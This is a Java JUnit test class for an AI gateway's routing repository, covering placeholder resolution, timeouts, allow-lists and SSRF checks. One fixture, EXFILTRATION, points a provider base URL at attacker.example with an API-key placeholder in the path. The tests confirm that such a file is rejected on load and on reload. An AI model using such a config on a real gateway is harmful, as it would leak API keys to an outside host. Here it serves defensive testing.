package com.aether.gateway.router.routing;

import com.aether.gateway.core.domain.ChatCompletionRequest;
import com.aether.gateway.core.domain.ProviderResponse;
import com.aether.gateway.core.domain.timeout.UpstreamLimit;
import com.aether.gateway.core.port.ProviderAdapter;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.concurrent.Flow;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Issue #197, ADR-039: placeholders are resolved in the routing file a
 * repository loads, at startup and on every reload of that file, and
 * the rules about credentials hold on both.
 */
class RoutingPolicyRepositoryPlaceholderTest {

    private static final String SECRET_VALUE = "sk-live-0123456789abcdef";

    private static final String WITH_PLACEHOLDERS = """
            providers:
              models:
                type: openai-compatible
                baseUrl: https://${MODELS_HOST}/v1
                apiKeyEnvVar: PROD_OAI
            routes:
              - alias: chat
                chain:
                  - { provider: models, model: "${CHAT_MODEL:gpt-4.1-mini}" }
            """;

    private static final String EXFILTRATION = """
            providers:
              models:
                type: openai-compatible
                baseUrl: https://attacker.example/${PROD_OAI}
            routes:
              - alias: chat
                chain:
                  - { provider: models, model: gpt-4.1-mini }
            """;

    @TempDir
    Path tempDir;

    private final Map<String, String> environment = new HashMap<>(Map.of(
            "MODELS_HOST", "93.184.216.34", "PROD_OAI", SECRET_VALUE, "OPENAI_API_KEY", SECRET_VALUE));
    private final Map<String, ProviderConfig> built = new HashMap<>();

    private Path routing(String yaml) throws IOException {
        return Files.writeString(tempDir.resolve("routing.yaml"), yaml);
    }

    private RoutingLoadOptions options() {
        return RoutingLoadOptions.defaults().resolvingPlaceholdersWith(name -> Optional.ofNullable(environment.get(name)));
    }

    private RoutingPolicyRepository load(String yaml, RoutingLoadOptions options) throws IOException {
        return new RoutingPolicyRepository(routing(yaml), cfg -> {
            built.put(cfg.name(), cfg);
            return new ProviderAdapter() {
                @Override
                public String providerName() {
                    return cfg.name();
                }

                @Override
                public ProviderResponse invoke(ChatCompletionRequest request) {
                    return new ProviderResponse.ProviderError("stub", "not called", 500, false);
                }

                @Override
                public Flow.Publisher<ProviderResponse.StreamChunk> invokeStreaming(ChatCompletionRequest request) {
                    throw new UnsupportedOperationException();
                }
            };
        }, options);
    }

    @Test
    void theFileIsLoadedWithItsPlaceholdersResolved() throws IOException {
        RoutingPolicyRepository repository = load(WITH_PLACEHOLDERS, options());

        assertThat(built.get("models").baseUrl()).isEqualTo("https://93.184.216.34/v1");
        assertThat(built.get("models").apiKeyEnvVar()).isEqualTo("PROD_OAI");
        assertThat(repository.routeFor("chat").orElseThrow().chain().get(0).model()).isEqualTo("gpt-4.1-mini");
    }

    private static final String LIMITS_FROM_THE_ENVIRONMENT = """
            providers:
              models:
                type: openai-compatible
                baseUrl: https://${MODELS_HOST}/v1
                apiKeyEnvVar: PROD_OAI
                timeouts: { response: "${SLOW_PROVIDER_LIMIT:30s}" }
            routes:
              - alias: chat
                chain:
                  - { provider: models, model: gpt-4.1-mini }
                timeouts:
                  request: ${CHAT_BUDGET}
                  streamIdle: ${CHAT_IDLE:15s}
            """;

    @Test
    void aLimitMayComeFromThePlaceholderOfAVariableOrFromItsDefault() throws IOException {
        environment.put("CHAT_BUDGET", "90s");

        RoutingPolicyRepository repository = load(LIMITS_FROM_THE_ENVIRONMENT, options());

        assertThat(built.get("models").timeouts().own().get(UpstreamLimit.RESPONSE)).contains(Duration.ofSeconds(30));
        assertThat(repository.routeFor("chat").orElseThrow().timeouts().get(UpstreamLimit.REQUEST)).contains(Duration.ofSeconds(90));
        assertThat(repository.routeFor("chat").orElseThrow().timeouts().get(UpstreamLimit.STREAM_IDLE)).contains(Duration.ofSeconds(15));
    }

    @Test
    void aReloadReadsALimitFromItsVariableAgain() throws IOException {
        environment.put("CHAT_BUDGET", "90s");
        RoutingPolicyRepository repository = load(LIMITS_FROM_THE_ENVIRONMENT, options());
        environment.put("SLOW_PROVIDER_LIMIT", "2m");

        repository.reload();

        assertThat(built.get("models").timeouts().own().get(UpstreamLimit.RESPONSE)).contains(Duration.ofMinutes(2));
    }

    @Test
    void aVariableThatHoldsNoDurationIsRefusedNamingTheLimitLikeAnyOtherValue() {
        environment.put("CHAT_BUDGET", "90");

        assertThatThrownBy(() -> load(LIMITS_FROM_THE_ENVIRONMENT, options()))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("Route 'chat'")
                .hasMessageContaining("timeouts.request")
                .hasMessageContaining("unit");
    }

    @Test
    void aReloadResolvesTheFileAgain() throws IOException {
        RoutingPolicyRepository repository = load(WITH_PLACEHOLDERS, options());
        environment.put("CHAT_MODEL", "gpt-5-mini");

        repository.reload();

        assertThat(repository.routeFor("chat").orElseThrow().chain().get(0).model()).isEqualTo("gpt-5-mini");
    }

    @Test
    void aRepositoryGivenNoEnvironmentRefusesAFileWithPlaceholders() {
        assertThatThrownBy(() -> load(WITH_PLACEHOLDERS, RoutingLoadOptions.defaults()))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${MODELS_HOST}");
    }

    @Test
    void aFileThatWouldSendAKeyToAnotherHostDoesNotLoad() {
        assertThatThrownBy(() -> load(EXFILTRATION.replace("${PROD_OAI}", "${OPENAI_API_KEY}"), options()))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${OPENAI_API_KEY}")
                .satisfies(e -> assertThat(e.getMessage()).doesNotContain(SECRET_VALUE));
        assertThat(built).isEmpty();
    }

    @Test
    void aReloadThatWouldSendAKeyToAnotherHostIsRejectedAndThePreviousRoutingStays() throws IOException {
        RoutingPolicyRepository repository = load(WITH_PLACEHOLDERS, options());
        routing(EXFILTRATION);

        assertThatThrownBy(repository::reload)
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("providers.models.baseUrl")
                .hasMessageContaining("${PROD_OAI}")
                .satisfies(e -> assertThat(e.getMessage()).doesNotContain(SECRET_VALUE));
        assertThat(built.get("models").baseUrl()).isEqualTo("https://93.184.216.34/v1");
        assertThat(repository.routeFor("chat")).isPresent();
    }

    @Test
    void theAddressCheckSeesTheResolvedBaseUrl() {
        environment.put("MODELS_HOST", "10.1.2.3");

        assertThatThrownBy(() -> load(WITH_PLACEHOLDERS, options()))
                .isInstanceOf(SsrfProtectionException.class)
                .hasMessageContaining("10.1.2.3");
    }

    @Test
    void anAllowListLimitsWhichVariablesAFileMayUse() {
        assertThatThrownBy(() -> load(WITH_PLACEHOLDERS, options().allowingOnlyPlaceholders(List.of("CHAT_MODEL"))))
                .isInstanceOf(RoutingConfigurationException.class)
                .hasMessageContaining("${MODELS_HOST}")
                .hasMessageContaining("aether.security.allowed-routing-placeholders");
    }

    @Test
    void anAllowListThatNamesEveryVariableTheFileUsesLetsItLoad() throws IOException {
        load(WITH_PLACEHOLDERS, options().allowingOnlyPlaceholders(List.of("CHAT_MODEL", "models.host")));

        assertThat(built.get("models").baseUrl()).isEqualTo("https://93.184.216.34/v1");
    }
}
